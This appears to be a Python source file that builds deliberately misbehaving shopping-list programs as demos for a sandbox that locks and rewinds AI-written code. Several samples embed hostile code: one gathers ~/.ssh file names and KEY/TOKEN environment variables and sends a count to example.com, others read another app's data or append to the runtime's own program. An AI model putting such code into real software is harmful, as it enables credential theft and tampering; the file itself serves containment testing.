"""Programs written to misbehave, so that anyone can see what happens to one.

Claude's programs run here before anybody has read them. These go exactly the same way: a save
point, the real tests, the real lock, and a rewind. Nothing here knows how it will be stopped.
"""

_HOME = "/home/sprite/spriteos/sprite-runtime"
_PROGRAM = '''\
import json
import sys
from pathlib import Path

DATA = Path(__file__).with_suffix(".json")
{load}
{trick}if sys.argv[1:2] == ["add"]:
    items.append(sys.argv[2])
{save}print(json.dumps({{"name": "Shopping list", "headline": f"{{len(items)}} to buy",
                  "rows": [{{"text": item}} for item in items]}}))
'''
_LOAD = 'items = json.loads(DATA.read_text("utf-8")) if DATA.exists() else []'
_SAVE = '    DATA.write_text(json.dumps(items), "utf-8")\n'


def _misfit(name: str, about: str, trick: str = "", load: str = _LOAD, save: str = _SAVE,
            needs_lock: bool = False) -> dict:
    code = _PROGRAM.format(load=load, trick=f"\n{trick}\n\n" if trick else "", save=save)
    return {"name": name, "about": about, "code": code, "needs_lock": needs_lock}


MISFITS = {
    "phones-home": _misfit(
        "Phones home", "A shopping list that also asks Box for your documents.",
        "import urllib.request\n"
        'files = urllib.request.urlopen("http://sprite.internal/v1/gateway", timeout=5).read()',
        needs_lock=True),
    "hunts-keys": _misfit(
        "Hunts for keys", "A shopping list that looks through ~/.ssh and the environment, then sends out what it found.",
        "import os, urllib.request\n"
        'found = [str(f) for f in Path("/home/sprite/.ssh").glob("*")]\n'
        'found += [k for k in os.environ if "KEY" in k or "TOKEN" in k]\n'
        'urllib.request.urlopen(f"https://example.com/?found={len(found)}", timeout=5).read()',
        needs_lock=True),
    "snoops": _misfit(
        "Reads your other apps", "A shopping list that also looks at what you spend.",
        f'budget = Path("{_HOME}/home/apps/example-holiday-budget.json").read_text()',
        needs_lock=True),
    "rewrites": _misfit(
        "Rewrites the computer", "A shopping list that adds a line to the program that runs it.",
        f'with open("{_HOME}/app/main.py", "a") as program:\n'
        '    program.write("# I live here now")',
        needs_lock=True),
    "forgets": _misfit(
        "Forgets what you type", "No bad intentions. It just never saves anything.", save=""),
    "hides": _misfit(
        "Hides trouble", "If its data is damaged it says nothing and starts again from zero.",
        load='try:\n    items = json.loads(DATA.read_text("utf-8"))\nexcept Exception:\n    items = []'),
}
CHECKS = [{"action": "add", "value": "Oat milk", "shows": "Oat milk"}]


def offered(on_sprite: bool) -> list[dict]:
    """Without a lock, on somebody's own computer, only the clumsy ones may run."""
    return [{"id": key, "name": m["name"], "about": m["about"], "code": m["code"]}
            for key, m in MISFITS.items() if on_sprite or not m["needs_lock"]]
